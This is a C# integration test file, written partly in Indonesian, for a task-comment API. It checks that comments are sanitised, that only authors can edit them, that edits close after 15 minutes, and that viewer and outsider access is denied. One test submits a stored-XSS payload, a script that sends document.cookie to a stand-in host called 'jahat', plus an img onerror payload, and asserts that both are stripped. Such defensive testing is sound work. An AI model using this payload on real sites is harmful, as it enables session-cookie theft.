using System.Net;
using System.Net.Http.Json;
using FluentAssertions;
using Oracle.ManagedDataAccess.Client;

namespace NexUS.Tasks.IntegrationTests;

/// <summary>NX-035: komentar tugas.</summary>
[Collection(OracleCollection.Name)]
[Trait("Category", "Oracle")]
public class TaskCommentEndpointTests(OracleTaskFixture fixture)
{
    private const long A = OracleTaskFixture.TenantA;

    private sealed record CommentBody(Guid Id, Guid TaskId, Guid AuthorId, string Body, DateTimeOffset? EditedAt, bool CanEdit, long RowVersion);

    private sealed record Page(List<CommentBody> Items, long TotalCount);

    private sealed record TaskBody(Guid Id);

    private async Task<(HttpClient Client, Guid User, Guid Project, Guid Task)> NewTaskAsync()
    {
        var user = fixture.NewUser(A);
        var project = await fixture.SeedProjectAsync(A, members: (user, "MEMBER"));
        var client = fixture.ClientAs(A, user);
        var response = await client.PostAsJsonAsync("/api/v1/tasks", new { projectId = project, title = "Tugas komentar" });
        response.StatusCode.Should().Be(HttpStatusCode.Created);
        return (client, user, project, (await response.Content.ReadFromJsonAsync<TaskBody>())!.Id);
    }

    private static async Task<CommentBody> PostedAsync(HttpClient client, Guid task, string body)
    {
        var response = await client.PostAsJsonAsync($"/api/v1/tasks/{task}/comments", new { body });
        response.StatusCode.Should().Be(HttpStatusCode.Created, await response.Content.ReadAsStringAsync());
        return (await response.Content.ReadFromJsonAsync<CommentBody>())!;
    }

    private static HttpRequestMessage WithIfMatch(HttpMethod method, string url, long version, object? body = null)
    {
        var request = new HttpRequestMessage(method, url) { Content = body is null ? null : JsonContent.Create(body) };
        request.Headers.TryAddWithoutValidation("If-Match", $"\"{version}\"");
        return request;
    }

    [Fact]
    public async Task Komentar_berisi_skrip_HTML_tersimpan_sebagai_teks_aman()
    {
        var (client, user, _, task) = await NewTaskAsync();

        var comment = await PostedAsync(client, task, "Cek <script>fetch('https://jahat/'+document.cookie)</script><img src=x onerror=alert(1)>ini ya");

        comment.Body.Should().Be("Cek ini ya");
        comment.AuthorId.Should().Be(user);
        comment.CanEdit.Should().BeTrue();
        var stored = (string)(await fixture.ScalarAsync(
            "SELECT TO_CHAR(BODY) FROM TASK_COMMENTS WHERE PUBLIC_ID = :id", OracleTaskFixture.Raw("id", comment.Id)))!;
        stored.Should().Be("Cek ini ya").And.NotContain("<");
        Convert.ToInt32(await fixture.ScalarAsync(
            "SELECT COUNT(*) FROM OUTBOX_MESSAGES WHERE TYPE LIKE '%TaskCommentedDomainEvent%' AND PAYLOAD LIKE :p",
            new OracleParameter("p", $"%{comment.Id}%"))).Should().Be(1);
    }

    [Fact]
    public async Task Daftar_urut_waktu_dan_hanya_penulis_yang_bisa_mengubah_atau_menghapus()
    {
        var (client, _, project, task) = await NewTaskAsync();
        var first = await PostedAsync(client, task, "Pertama");
        var other = fixture.NewUser(A);
        await fixture.AddMemberAsync(A, project, other, "MEMBER");
        var otherClient = fixture.ClientAs(A, other);
        await PostedAsync(otherClient, task, "Kedua");

        var page = (await otherClient.GetFromJsonAsync<Page>($"/api/v1/tasks/{task}/comments"))!;
        page.Items.Select(c => c.Body).Should().Equal("Pertama", "Kedua");
        page.Items[0].CanEdit.Should().BeFalse("bukan penulisnya");

        var url = $"/api/v1/tasks/{task}/comments/{first.Id}";
        (await otherClient.SendAsync(WithIfMatch(HttpMethod.Put, url, first.RowVersion, new { body = "Dibajak" })))
            .StatusCode.Should().Be(HttpStatusCode.Forbidden);
        (await otherClient.SendAsync(WithIfMatch(HttpMethod.Delete, url, first.RowVersion))).StatusCode.Should().Be(HttpStatusCode.Forbidden);

        var edited = await client.SendAsync(WithIfMatch(HttpMethod.Put, url, first.RowVersion, new { body = "Pertama (revisi)" }));
        edited.StatusCode.Should().Be(HttpStatusCode.OK);
        var body = (await edited.Content.ReadFromJsonAsync<CommentBody>())!;
        body.EditedAt.Should().NotBeNull();
        (await client.SendAsync(WithIfMatch(HttpMethod.Delete, url, first.RowVersion))).StatusCode.Should().Be(HttpStatusCode.Conflict, "versi basi");
        (await client.SendAsync(WithIfMatch(HttpMethod.Delete, url, body.RowVersion))).StatusCode.Should().Be(HttpStatusCode.NoContent);

        (await client.GetFromJsonAsync<Page>($"/api/v1/tasks/{task}/comments"))!.Items.Select(c => c.Body).Should().Equal("Kedua");
    }

    [Fact]
    public async Task Lewat_15_menit_tidak_bisa_diubah()
    {
        var (client, _, _, task) = await NewTaskAsync();
        var comment = await PostedAsync(client, task, "Lama");
        await fixture.ExecuteAsync("UPDATE TASK_COMMENTS SET POSTED_AT = SYSTIMESTAMP - INTERVAL '16' MINUTE WHERE PUBLIC_ID = :id",
            OracleTaskFixture.Raw("id", comment.Id));

        (await client.SendAsync(WithIfMatch(HttpMethod.Put, $"/api/v1/tasks/{task}/comments/{comment.Id}", comment.RowVersion, new { body = "Telat" })))
            .StatusCode.Should().Be(HttpStatusCode.UnprocessableEntity);
        (await client.GetFromJsonAsync<CommentBody>($"/api/v1/tasks/{task}/comments/{comment.Id}"))!.CanEdit.Should().BeFalse();
    }

    [Fact]
    public async Task Bukan_anggota_tidak_bisa_membaca_dan_pengamat_tidak_bisa_menulis()
    {
        var (_, _, project, task) = await NewTaskAsync();
        var outsider = fixture.NewUser(A);
        (await fixture.ClientAs(A, outsider).GetAsync($"/api/v1/tasks/{task}/comments")).StatusCode.Should().Be(HttpStatusCode.Forbidden);

        var viewer = fixture.NewUser(A);
        await fixture.AddMemberAsync(A, project, viewer, "VIEWER");
        var viewerClient = fixture.ClientAs(A, viewer);
        (await viewerClient.GetAsync($"/api/v1/tasks/{task}/comments")).StatusCode.Should().Be(HttpStatusCode.OK);
        (await viewerClient.PostAsJsonAsync($"/api/v1/tasks/{task}/comments", new { body = "Halo" })).StatusCode.Should().Be(HttpStatusCode.Forbidden);
    }
}
